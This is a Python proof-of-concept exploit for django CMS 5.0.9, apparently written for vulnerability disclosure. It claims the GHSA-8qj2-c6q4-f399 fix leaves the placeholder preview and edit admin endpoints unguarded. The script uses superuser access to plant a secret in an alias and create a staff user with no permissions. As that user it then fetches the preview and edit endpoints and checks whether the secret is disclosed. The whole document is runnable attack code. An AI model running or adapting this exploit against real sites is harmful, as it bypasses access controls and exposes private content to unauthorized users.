#!/usr/bin/env python3
"""django CMS 5.0.9: the GHSA-8qj2-c6q4-f399 fix gates only the *structure* endpoint for
non-PageContent objects; the sibling preview/edit endpoints of the same admin view family
still render the object's placeholder content to any staff user.
usage: python3 -I proof.py http://127.0.0.1:8000"""
import sys, re, secrets, http.cookiejar, urllib.request, urllib.parse, urllib.error

B = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8000").rstrip("/")
PW = "Local-test-only-0001!"
ADMIN = ("siteadmin", PW)        # used ONLY to set up test data; the attack uses a no-permission staff user

def fail(msg):
    print("FAIL:", msg); print("PROOF: NOT SHOWN"); sys.exit(1)

class S:
    def __init__(self):
        self.cj = http.cookiejar.CookieJar()
        self.op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.cj))
    def req(self, path, data=None):
        url = path if path.startswith("http") else B + path
        if data is not None:
            data = urllib.parse.urlencode(data, doseq=True).encode()
        r = urllib.request.Request(url, data=data, headers={"Referer": url})
        try:
            resp = self.op.open(r, timeout=60); return resp.status, resp.read().decode("utf-8", "replace"), resp.geturl()
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace"), url
    def csrf(self, html):
        m = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', html)
        return m.group(1) if m else next((c.value for c in self.cj if c.name == "csrftoken"), "")
    def post_form(self, path, fields):
        s, html, _ = self.req(path)
        if s != 200: fail(f"GET {path} -> {s}")
        d = {"csrfmiddlewaretoken": self.csrf(html)}; d.update(fields)
        return self.req(path, d)
    def login(self, user, pw):
        s, html, _ = self.req("/en/admin/login/")
        s, html, url = self.req("/en/admin/login/?next=/en/admin/", {
            "csrfmiddlewaretoken": self.csrf(html), "username": user, "password": pw, "next": "/en/admin/"})
        s2, _, u2 = self.req("/en/admin/")
        return s2 == 200 and "/login/" not in u2

tag = secrets.token_hex(4)
SECRET = f"ALIAS-SECRET-{tag}"

# ---------- setup (as superuser, only to create data) ----------
adm = S()
if not adm.login(*ADMIN): fail("cannot log in as siteadmin for setup")

# 1. fresh staff user with NO permissions at all
uname = f"lowstaff_{tag}"
s, html, url = adm.post_form("/en/admin/auth/user/add/", {
    "username": uname, "usable_password": "true", "password1": PW, "password2": PW, "_continue": "1"})
m = re.search(r"/auth/user/(\d+)/change/", url)
if not m: fail(f"user add failed ({s})")
uid = m.group(1)
chg = f"/en/admin/auth/user/{uid}/change/"
s, html, _ = adm.req(chg)
dj = re.search(r'name="date_joined_0"[^>]*value="([^"]*)"', html); dj1 = re.search(r'name="date_joined_1"[^>]*value="([^"]*)"', html)
s, html, url = adm.req(chg, {"csrfmiddlewaretoken": adm.csrf(html), "username": uname, "first_name": "", "last_name": "",
    "email": "", "is_active": "on", "is_staff": "on", "date_joined_0": dj.group(1) if dj else "2026-01-01",
    "date_joined_1": dj1.group(1) if dj1 else "00:00:00", "initial-date_joined_0": "", "initial-date_joined_1": "", "_save": "1"})
if s != 200 or "/change/" in url and "errornote" in html: fail("could not mark user as staff")

# 2. alias category + alias with a Note plugin holding a secret
s, html, url = adm.post_form("/en/admin/djangocms_alias/category/add/", {"name": f"Private-{tag}", "_continue": "1"})
m = re.search(r"/category/(\d+)/change/", url)
if not m: fail(f"category add failed ({s})")
cat = m.group(1)
s, html, url = adm.post_form("/en/admin/djangocms_alias/alias/add/", {
    "content__name": f"Private alias {tag}", "category": cat, "site": "", "content__language": "en",
    "initial-content__language": "en", "_save": "1"})
s, html, _ = adm.req("/en/admin/djangocms_alias/aliascontent/")
links = re.findall(r'/admin/cms/placeholder/object/(\d+)/preview/(\d+)/', html)
if not links: fail("alias content not found")
ct, oid = max(links, key=lambda t: int(t[1]))
s, html, _ = adm.req(f"/en/admin/cms/placeholder/object/{ct}/structure/{oid}/")
ph = re.search(r'"placeholder_id":\s*"(\d+)"', html)
if s != 200 or not ph: fail("could not find alias placeholder")
add = (f"/en/admin/cms/placeholder/add-plugin/?placeholder_id={ph.group(1)}&plugin_type=NotePlugin"
       f"&plugin_language=en&plugin_position=1")
s, html, _ = adm.post_form(add, {"body": SECRET})
s, html, _ = adm.req(f"/en/admin/cms/placeholder/object/{ct}/preview/{oid}/")
if SECRET not in html: fail("setup: secret not in alias content as superuser")
print(f"setup: user {uname} (staff, no perms), alias content ct={ct} id={oid} holding {SECRET}")

# ---------- attacker ----------
low = S()
if not low.login(uname, PW): fail("low user cannot log in")

# control: the permission rules deny this user any access to the alias
s1, _, _ = low.req(f"/en/admin/djangocms_alias/aliascontent/{oid}/change/")
s2, b2, _ = low.req(f"/en/admin/cms/placeholder/object/{ct}/structure/{oid}/")
print(f"control: admin change view -> {s1}; fixed structure endpoint -> {s2}")
if s1 not in (403, 302) or s2 != 404 or SECRET in b2:
    fail("control did not hold (structure endpoint not protected?)")

# gap: preview and edit endpoints of the same object
shown = False
for ep in ("preview", "edit"):
    s, body, _ = low.req(f"/en/admin/cms/placeholder/object/{ct}/{ep}/{oid}/")
    leak = SECRET in body
    print(f"gap: {ep} endpoint -> {s}, secret disclosed: {leak}")
    shown |= (s == 200 and leak)
if shown:
    print("PROOF: OK"); sys.exit(0)
fail("preview/edit endpoints did not disclose content")
